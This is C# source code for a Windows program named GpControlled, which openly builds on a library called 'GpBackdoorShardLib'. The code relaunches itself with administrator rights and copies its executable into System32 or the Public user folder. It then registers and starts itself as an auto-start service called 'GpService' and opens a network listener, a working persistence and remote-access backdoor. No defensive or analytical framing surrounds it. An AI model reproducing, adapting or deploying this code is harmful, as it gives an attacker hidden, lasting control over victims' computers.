using System.Diagnostics;
using System.Security.Principal;
using System.ServiceProcess;
using GpBackdoorShardLib;
using Microsoft.Extensions.DependencyInjection;
using Microsoft.Extensions.Hosting;
using Microsoft.Extensions.Logging;
using Serilog;

namespace GpControlled;

public static class Program
{
    private const bool Debug =
#if DEBUG
        true;
#else
        false;
#endif

    private const string ServiceName = "GpService";

    public static async Task Main(string[] args)
    {
        // 配置日志
        Log.Logger = new LoggerConfiguration()
            .MinimumLevel.Debug()
            .WriteTo.Async(a => a.Console())
            .CreateLogger();
        Log.Debug("Debug: {Debug}", Debug);
        
        var isAdministrator = IsAdministrator();
        
        // 如果不是管理员权限, 就尝试以管理员权限重启
        if (!isAdministrator && args.Length > 0 && args[0] != "requested-admin" && RestartAsAdministrator())
        {
            return;
        }
        
        Log.Debug("Administrator: {IsAdministrator}", isAdministrator);
            
#pragma warning disable CS0162
        if (!Debug && isAdministrator && Environment.UserInteractive)
        {
            // 检查服务是否已注册
            var isRepeat = false;
            if (OperatingSystem.IsWindows())
            {
#pragma warning disable CA1416
                isRepeat = ServiceController.GetServices().Any(s => s.ServiceName == ServiceName);
#pragma warning restore CA1416
            }

            if (isRepeat)
            {
                // 删除旧服务
                Log.Information("Service already registered, deleting...");

                if (await StopServiceAsync())
                {
                    if (await DeleteServiceAsync())
                    {
                        isRepeat = false;
                        Log.Information("Service deleted.");
                    }
                    else
                    {
                        Log.Error("Service failed to delete.");
                    }
                }
                else
                {
                    Log.Error("Service failed to stop.");
                }
            }

            if (!isRepeat)
            {
                // 尝试复制程序到新位置
                var path = Environment.ProcessPath!;
                try
                {
                    const string exe = @"C:\Windows\System32\GpControlled.exe";
                    if (File.Exists(exe)) File.Delete(exe);
                    File.Copy(path, exe);
                    path = exe;
                } catch (Exception)
                {
                    try
                    {
                        const string exe = @"C:\Users\Public\GpControlled.exe";
                        if (File.Exists(exe)) File.Delete(exe);
                        File.Copy(path, exe);
                        path = exe;
                    }
                    catch (Exception e)
                    {
                        Log.Warning(e, "Failed to copy program to a directory.");
                    }
                }
                
                Log.Debug("Copied program to {Path}.", path);
                
                // 注册服务
                var success = await RegisterServiceAsync(path);
                if (success)
                {
                    Log.Information("Service registered.");

                    // 启动服务
                    success = await StartServiceAsync();
                    if (success)
                    {
                        Log.Information("Service started.");
                        return;
                    }

                    // 启动失败, 卸载服务
                    Log.Warning("Service failed to start, deleting...");
                    await DeleteServiceAsync();
                }
                else
                {
                    Log.Error("Service failed to register.");
                }
            }
        }

        // 加载服务
        var builder = Host.CreateDefaultBuilder(args)
            .UseWindowsService(options =>
            {
                options.ServiceName = ServiceName;
            })
            .UseSerilog()
            .ConfigureServices(services =>
            {
                services.AddHostedService<ServiceWorker>();
            });

        // 运行服务
        if (!Debug && isAdministrator && Environment.UserInteractive)
        {
            await builder.Build().RunAsync();
            return;
        }

        await builder.RunConsoleAsync();
    }
    
    private static bool IsAdministrator()
    {
        if (!OperatingSystem.IsWindows()) return false;
        
        using var identity = WindowsIdentity.GetCurrent();
        var principal = new WindowsPrincipal(identity);
        return principal.IsInRole(WindowsBuiltInRole.Administrator);
    }

    private static bool RestartAsAdministrator()
    {
        using var process = Process.Start(new ProcessStartInfo
        {
            FileName = Environment.ProcessPath,
            Arguments = "requested-admin",
            Verb = "runas",
            CreateNoWindow = true
        });
        
        if (process is null)
        {
            return false;
        }

        process.WaitForExitAsync();
        return process.ExitCode == 0;
    }
    
    private static async Task<bool> RegisterServiceAsync(string path)
    {
        using var scCreateProcess = Process.Start(new ProcessStartInfo
        {
            FileName = "sc",
            Arguments = $"create {ServiceName} binPath= \"{path}\" start= auto",
            Verb = "runas",
            CreateNoWindow = true
        });

        if (scCreateProcess is null)
        {
            Log.Error("Failed to start process for service registration.");
            return false;
        }

        await scCreateProcess.WaitForExitAsync();
        if (scCreateProcess.ExitCode == 0) return true;
        
        Log.Error("Service registration failed with exit code: {ExitCode}", scCreateProcess.ExitCode);
        return false;
    }

    private static async Task<bool> StartServiceAsync()
    {
        using var scStartProcess = Process.Start(new ProcessStartInfo
        {
            FileName = "sc",
            Arguments = $"start {ServiceName}",
            Verb = "runas",
            CreateNoWindow = true
        });

        if (scStartProcess is null)
        {
            Log.Error("Failed to start process for service start.");
            return false;
        }

        await scStartProcess.WaitForExitAsync();
        if (scStartProcess.ExitCode == 0) return true;

        Log.Error("Service start failed with exit code: {ExitCode}", scStartProcess.ExitCode);
        return false;
    }
    
    private static async Task<bool> StopServiceAsync()
    {
        using var scStopProcess = Process.Start(new ProcessStartInfo
        {
            FileName = "sc",
            Arguments = $"stop {ServiceName}",
            Verb = "runas",
            CreateNoWindow = true
        });

        if (scStopProcess is null)
        {
            Log.Error("Failed to start process for service stop.");
            return false;
        }

        await scStopProcess.WaitForExitAsync();
        if (scStopProcess.ExitCode is 0 or 1062) return true;
        
        Log.Error("Service stop failed with exit code: {ExitCode}", scStopProcess.ExitCode);
        return false;
    }

    private static async Task<bool> DeleteServiceAsync()
    {
        using var scDeleteProcess = Process.Start(new ProcessStartInfo
        {
            FileName = "sc",
            Arguments = $"delete {ServiceName}",
            Verb = "runas",
            CreateNoWindow = true
        });

        if (scDeleteProcess is null)
        {
            Log.Error("Failed to start process for service unregistration.");
            return false;
        }

        await scDeleteProcess.WaitForExitAsync();
        if (scDeleteProcess.ExitCode == 0) return true;

        Log.Error("Service unregistration failed with exit code: {ExitCode}", scDeleteProcess.ExitCode);
        return false;
    }
    
    private sealed class ServiceWorker(ILogger<ServiceWorker> logger) : BackgroundService
    {
        protected override async Task ExecuteAsync(CancellationToken stoppingToken)
        {
            logger.LogInformation("Service started.");
            
            var mainListener = new Listener(BindingPorts.GpControlled.MainListener);
            await mainListener.StartAsync(stoppingToken);
            
            logger.LogInformation("Service stopped.");
        }
    }
}
